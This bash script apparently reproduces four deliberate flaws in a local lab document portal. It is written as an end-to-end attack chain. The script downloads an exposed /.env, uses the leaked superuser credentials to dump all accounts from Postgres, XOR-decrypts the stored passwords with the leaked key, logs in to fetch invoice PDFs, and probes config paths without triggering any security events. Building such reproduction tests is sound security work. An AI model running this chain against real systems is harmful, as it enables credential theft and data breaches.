#!/usr/bin/env bash
# Reproduce the four weaknesses of the vulnerable main branch (local 127.0.0.1 only).
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23720}"
DB_PORT="${LAB_DB_PORT:-23721}"
BASE_URL="http://127.0.0.1:${PORT}"
PROBE_IMAGE="postgres:16-alpine"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-doc-portal-lab" and d.get("accounts_seeded")==4 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-doc-portal-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

echo "=== [1] Layer 1: the settings file is downloadable from the web root ==="
env_code="$(curl -sS -o "$TMP_DIR/leaked.env" -w '%{http_code}' -m 5 "${BASE_URL}/.env")"
if [[ "$env_code" != "200" ]]; then
  echo "FAIL: expected GET /.env to return 200 on vulnerable main, got ${env_code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/leaked.env" "$TMP_DIR/leaked.json" <<'PY'
import json, pathlib, sys
cfg = {}
for line in pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").splitlines():
    line = line.strip()
    if line and not line.startswith("#") and "=" in line:
        k, v = line.split("=", 1)
        cfg[k.strip()] = v.strip()
need = ("DB_HOST", "DB_NAME", "DB_USER", "DB_PASSWORD", "PASSWORD_ENC_KEY")
missing = [k for k in need if not cfg.get(k)]
if missing:
    sys.exit(f"FAIL: leaked settings file lacks {missing}")
pathlib.Path(sys.argv[2]).write_text(json.dumps(cfg), encoding="utf-8")
print(f"REPRODUCED Layer 1: GET /.env returned the settings file with keys {sorted(cfg)} (DB credentials and the password encryption key).")
PY

leaked_user="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["DB_USER"])' "$TMP_DIR/leaked.json")"
leaked_pass="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["DB_PASSWORD"])' "$TMP_DIR/leaked.json")"
leaked_db="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["DB_NAME"])' "$TMP_DIR/leaked.json")"

echo "=== [2] Layer 2: the production DB accepts the leaked credentials from the public side ==="
db_cid="$(docker compose ps -q db)"
gw_cid="$(docker compose ps -q gateway)"
if [[ -z "$db_cid" || -z "$gw_cid" ]]; then
  echo "ERROR: db or gateway container is not running in this compose project" >&2
  exit 1
fi
docker inspect -f '{{json .NetworkSettings.Ports}}' "$db_cid" > "$TMP_DIR/db_ports.json"
docker inspect -f '{{json .NetworkSettings.Networks}}' "$gw_cid" > "$TMP_DIR/gw_nets.json"
python3 - "$TMP_DIR/db_ports.json" "$DB_PORT" <<'PY'
import json, pathlib, socket, sys
ports = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
binds = ports.get("5432/tcp") or []
if not any(b.get("HostIp") == "127.0.0.1" and b.get("HostPort") == sys.argv[2] for b in binds):
    sys.exit(f"FAIL: expected db 5432 to be published on 127.0.0.1:{sys.argv[2]}, got {ports}")
s = socket.socket()
s.settimeout(3)
try:
    s.connect(("127.0.0.1", int(sys.argv[2])))
except OSError as e:
    sys.exit(f"FAIL: expected TCP connect to published DB port to succeed: {e}")
finally:
    s.close()
print(f"REPRODUCED Layer 2a: DB port 5432 is published on 127.0.0.1:{sys.argv[2]} and accepts TCP connections.")
PY
public_net="$(python3 -c 'import json,sys; n=sorted(json.load(open(sys.argv[1]))); print(n[0] if n else "")' "$TMP_DIR/gw_nets.json")"
if [[ -z "$public_net" ]]; then
  echo "ERROR: could not determine the gateway (public-side) network" >&2
  exit 1
fi
# A throwaway container on the gateway's public-side network stands in for "an outside host".
docker run --rm --pull never --network "$public_net" -e PGPASSWORD="$leaked_pass" "$PROBE_IMAGE" \
  psql -h db -p 5432 -U "$leaked_user" -d "$leaked_db" -v ON_ERROR_STOP=1 -X -q -t -A -F '|' \
  -c "SELECT 'super', rolsuper::text, '', '' FROM pg_roles WHERE rolname = current_user UNION ALL SELECT 'acct', email, company_name, password_enc FROM (SELECT * FROM portal_accounts ORDER BY account_id) a;" \
  > "$TMP_DIR/dumped.txt"
python3 - "$TMP_DIR/dumped.txt" "$TMP_DIR/leaked.json" "$public_net" <<'PY'
import json, pathlib, sys
rows = [ln.split("|") for ln in pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").splitlines() if ln.strip()]
supers = [r for r in rows if r[0] == "super"]
accts = [r for r in rows if r[0] == "acct"]
if supers != [["super", "true", "", ""]]:
    sys.exit(f"FAIL: expected the leaked DB role to be SUPERUSER, got {supers}")
if len(accts) != 4 or accts[0][1] != "taro.yamada@example.invalid":
    sys.exit(f"FAIL: expected 4 account rows starting with taro.yamada, got {len(accts)}")
pathlib.Path(sys.argv[1] + ".json").write_text(json.dumps(accts, ensure_ascii=False), encoding="utf-8")
print(f"REPRODUCED Layer 2b: from network '{sys.argv[3]}' the leaked SUPERUSER credentials read all {len(accts)} accounts (company, email, stored password).")
PY

echo "=== [3] Layer 3: stored passwords decrypt with the key from the same settings file ==="
python3 - "$TMP_DIR/dumped.txt.json" "$TMP_DIR/leaked.json" "$TMP_DIR/cracked.txt" <<'PY'
import base64, hashlib, json, pathlib, sys
accts = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
key = hashlib.sha256(json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))["PASSWORD_ENC_KEY"].encode()).digest()
def dec(token):
    raw = base64.b64decode(token)
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(raw)).decode("utf-8")
plain = {a[1]: dec(a[3]) for a in accts}
if plain.get("taro.yamada@example.invalid") != "Sample-Pass-2026":
    sys.exit(f"FAIL: expected decrypted password for taro.yamada to be the seeded one")
if accts[0][3] != accts[1][3]:
    sys.exit("FAIL: expected accounts 1 and 2 (same password) to have identical ciphertext")
pathlib.Path(sys.argv[3]).write_text(plain["taro.yamada@example.invalid"], encoding="utf-8")
print(f"REPRODUCED Layer 3: all {len(plain)} stored passwords decrypted; accounts 1 and 2 share one ciphertext (same password).")
PY
cracked="$(cat "$TMP_DIR/cracked.txt")"
python3 - "$BASE_URL" "$cracked" <<'PY'
import json, sys, urllib.request
base, pw = sys.argv[1], sys.argv[2]
req = urllib.request.Request(f"{base}/api/login", data=json.dumps({"email": "taro.yamada@example.invalid", "password": pw}).encode(),
                             headers={"Content-Type": "application/json"}, method="POST")
with urllib.request.urlopen(req, timeout=5) as r:
    if r.status != 200:
        sys.exit(f"FAIL: login with decrypted password returned {r.status}")
    token = json.load(r)["token"]
req = urllib.request.Request(f"{base}/api/documents", headers={"Authorization": f"Bearer {token}"})
with urllib.request.urlopen(req, timeout=5) as r:
    docs = json.load(r)
if [d["doc_no"] for d in docs["items"]] != ["INV-2026-0101", "DN-2026-0102"]:
    sys.exit(f"FAIL: unexpected document list {docs}")
req = urllib.request.Request(f"{base}/api/documents/101/pdf", headers={"Authorization": f"Bearer {token}"})
with urllib.request.urlopen(req, timeout=5) as r:
    if not r.read().startswith(b"%PDF-"):
        sys.exit("FAIL: expected a PDF body")
print("REPRODUCED Layer 3b: the decrypted password logs in as taro.yamada and reaches the invoice/delivery-note PDFs.")
PY

echo "=== [4] Layer 4: settings-file probes and failed logins leave no security event ==="
pre_events="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM security_events;")"
for path in "/.env" "/.git/config" "/config/app.env"; do
  curl -s -o /dev/null -m 5 "${BASE_URL}${path}" || true
done
bad_login='{"email":"taro.yamada@example.invalid","password":"Wrong-Pass-0000"}'
bad_code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -H 'Content-Type: application/json' -d "$bad_login" "${BASE_URL}/api/login")"
if [[ "$bad_code" != "401" ]]; then
  echo "FAIL: expected wrong-password login to return 401, got ${bad_code}" >&2
  exit 1
fi
post_events="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM security_events;")"
if [[ -z "$pre_events" || "$post_events" != "$pre_events" ]]; then
  echo "FAIL: expected no new security events on vulnerable main (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: 3 settings-file probes and 1 failed login produced 0 security events (pre=${pre_events}, post=${post_events})."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
